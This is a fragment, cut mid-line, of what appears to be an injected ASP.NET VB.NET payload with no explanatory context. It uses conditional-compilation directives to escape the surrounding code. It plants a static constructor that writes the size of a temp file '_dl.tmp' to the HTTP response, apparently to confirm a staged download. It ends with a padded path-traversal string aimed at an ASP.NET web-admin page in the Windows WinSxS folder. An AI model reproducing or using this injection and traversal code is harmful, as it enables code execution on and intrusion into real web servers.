:",1)
#If P=0
End Sub
Shared Sub New
Dim f=My.Computer.FileSystem.SpecialDirectories.Temp&"\_dl.tmp"
Dim r=HttpContext.Current.Response
Dim i As New System.IO.FileInfo(f)
If i.Exists Then
r.Write("SZ="&i.Length)
Else
r.Write("SZ=0")
End If
r.End
End Sub'/
Sub R(__ctrl)
#Const P=1
#EndIf
'b41e0f5a/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90/default.aspx/sssssssssssssssssssssssssssssssssssssssssssss/..
